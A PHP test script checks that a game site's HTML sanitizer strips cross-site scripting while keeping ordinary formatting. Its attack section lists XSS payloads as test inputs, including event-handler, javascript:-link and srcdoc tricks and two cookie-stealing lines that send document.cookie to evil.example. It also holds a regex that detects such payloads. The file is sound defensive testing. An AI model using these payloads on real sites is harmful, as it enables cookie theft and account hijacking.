<?php
// test_safe_html.php: checks safe_html() (werewolf/php/common.php) against attacks and
// ordinary formatting. In the dev VM:
//   docker compose exec -T web php /opt/werewolf/test_safe_html.php
// CASSY_ROOT=/some/dir runs it against another copy of the site (default /var/www/html).

include_once (getenv('CASSY_ROOT') ?: '/var/www/html') . '/php/common.php';

$pass = 0;
$fail = 0;

function report(bool $ok, string $label, string $detail = ''): void {
  global $pass, $fail;
  $ok ? $pass++ : $fail++;
  printf("  %s  %s\n%s", $ok ? 'ok  ' : 'FAIL', $label, $ok || $detail === '' ? '' : "        $detail\n");
}

/** safe_html($in, $tags) must give exactly $want. */
function same(string $label, string $in, string $want, string $tags = ''): void {
  $got = safe_html($in, $tags);
  report($got === $want, $label, "in   " . var_export($in, true) . "\n        want " . var_export($want, true) . "\n        got  " . var_export($got, true));
}

/** Nothing in the result may run script or load something it shouldn't. */
function harmless(string $label, string $in, string $tags = ''): void {
  $got = safe_html($in, $tags);
  $bad = preg_match('/<\s*(script|style|svg|math|object|embed|param|applet|base|link|meta|form|input|textarea)\b|\son[a-z]+\s*=|javascript:|vbscript:|data:|srcdoc|style\s*=/i', $got);
  if ( stripos($tags, '<iframe>') === false ) {
    $bad = $bad || preg_match('/<\s*iframe/i', $got);
  }
  report(! $bad, $label, "in   " . var_export($in, true) . "\n        got  " . var_export($got, true));
}

echo "Ordinary text and formatting (unchanged)\n";
same('plain text', 'Vote: Bob', 'Vote: Bob');
same('ampersand without tags', 'Cops & Robbers', 'Cops & Robbers');
same('empty gives a space, as before', '', ' ');
same('bold', '<b>Vote: Bob</b>', '<b>Vote: Bob</b>');
same('italic and underline', 'a <i>b</i> <u>c</u>', 'a <i>b</i> <u>c</u>');
same('line break', 'one<br>two', 'one<br>two');
same('strike', '<strike>no</strike>', '<strike>no</strike>');
same('list', '<ul><li>a</li><li>b</li></ul>', '<ul><li>a</li><li>b</li></ul>');
same('font colour', '<font color="red">hi</font>', '<font color="red">hi</font>');
same('font hex colour and size', '<font color="#ff0000" size="+1">hi</font>', '<font color="#ff0000" size="+1">hi</font>');
same('link (when allowed)', '<a href="https://boardgamegeek.com/thread/1">t</a>', '<a href="https://boardgamegeek.com/thread/1">t</a>', '<a>');
same('relative link', '<a href="/game/123">g</a>', '<a href="/game/123">g</a>', '<a>');
same('new-tab link gets rel', '<a href="https://x.com/" target="_blank">x</a>', '<a href="https://x.com/" target="_blank" rel="noopener noreferrer">x</a>', '<a>');
same('hover text on any allowed tag', '<font color="blue" title="+1 food">Farm</font>', '<font color="blue" title="+1 food">Farm</font>');
same('target _new link gets rel', '<a href="https://x.com/" target="_new">x</a>', '<a href="https://x.com/" target="_new" rel="noopener noreferrer">x</a>', '<a>');
same('custom automod tags', '<lynch>Day</lynch> <night>N</night>', '<lynch>Day</lynch> <night>N</night>', '<lynch><night><tiebreaker>');

echo "Tags that aren't allowed (removed, text kept)\n";
same('div', '<div>hello</div>', 'hello');
same('link where not allowed', '<a href="https://x.com/">x</a>', 'x');
same('comment', 'a<!-- hidden -->b', 'ab');
same('heart is text', 'I <3 you', 'I &lt;3 you');

echo "Attacks\n";
same('script removed with its code', 'hi<script>alert(1)</script>!', 'hi!');
same('event attribute on an allowed tag', '<b onmouseover="alert(1)">x</b>', '<b>x</b>');
same('style attribute', '<b style="position:fixed">x</b>', '<b>x</b>');
same('javascript link', '<a href="javascript:alert(1)">x</a>', '<a>x</a>', '<a>');
harmless('javascript link, mixed case and spaces', '<a href=" JaVa	Script:alert(1)">x</a>', '<a>');
harmless('javascript link, entity-encoded', '<a href="jav&#x61;script&colon;alert(1)">x</a>', '<a>');
harmless('data: link', '<a href="data:text/html,<script>alert(1)</script>">x</a>', '<a>');
harmless('svg onload', '<svg onload="alert(1)"><circle/></svg>');
harmless('img onerror (img allowed)', '<img src="x" onerror="alert(1)">', '<img>');
same('img javascript src', '<img src="javascript:alert(1)">', '<img>', '<img>');
harmless('object/embed never allowed', '<object data="x.swf"><param name="a" value="b"><embed src="x.swf"></object>', '<img><object><param><embed><a>');
harmless('iframe not allowed', '<iframe src="https://evil.example/"></iframe>');
harmless('iframe to another site', '<iframe src="https://evil.example/"></iframe>', '<iframe>');
harmless('iframe srcdoc', '<iframe src="https://calendar.google.com/calendar/embed" srcdoc="<script>alert(1)</script>"></iframe>', '<iframe>');
harmless('quote tricks', '<b title=">" onmouseover=alert(1)>x</b>');
harmless('unclosed tag', '<b onmouseover=alert(1) x');
harmless('nested script in allowed tag', '<b><i><script>alert(1)</script></i></b>');
harmless('style tag', '<style>body{display:none}</style>x');
harmless('textarea breakout', '<textarea><script>alert(1)</script></textarea>');
harmless('noscript trick', '<noscript><p title="</noscript><img src=x onerror=alert(1)>">', '<img>');
harmless('form and input', '<form action="https://evil.example/"><input name="password"></form>');
harmless('meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.example/">');
harmless('your old attack', "<script>new Image().src='https://evil.example/x.gif?p='+document.cookie</script>");
harmless('cookie theft via img', '<img src="https://evil.example/x.gif" onload="this.src+=document.cookie">', '<img>');

echo "Google Calendar embed (calendar guide)\n";
same('calendar iframe kept', '<iframe src="https://calendar.google.com/calendar/embed?src=a%40group.calendar.google.com" width="640" height="400" frameborder="0" scrolling="no" style="border:0"></iframe>',
  '<iframe src="https://calendar.google.com/calendar/embed?src=a%40group.calendar.google.com" width="640" height="400" frameborder="0" scrolling="no"></iframe>', '<iframe>');
same('old calendar address kept', '<iframe src="http://www.google.com/calendar/embed?src=a"></iframe>', '<iframe src="http://www.google.com/calendar/embed?src=a"></iframe>', '<iframe>');

same('calendar address starting with //', '<iframe src="//www.google.com/calendar/embed?src=a"></iframe>', '<iframe src="//www.google.com/calendar/embed?src=a"></iframe>', '<iframe>');

printf("\n%d passed, %d failed\n", $pass, $fail);
exit($fail ? 1 : 0);
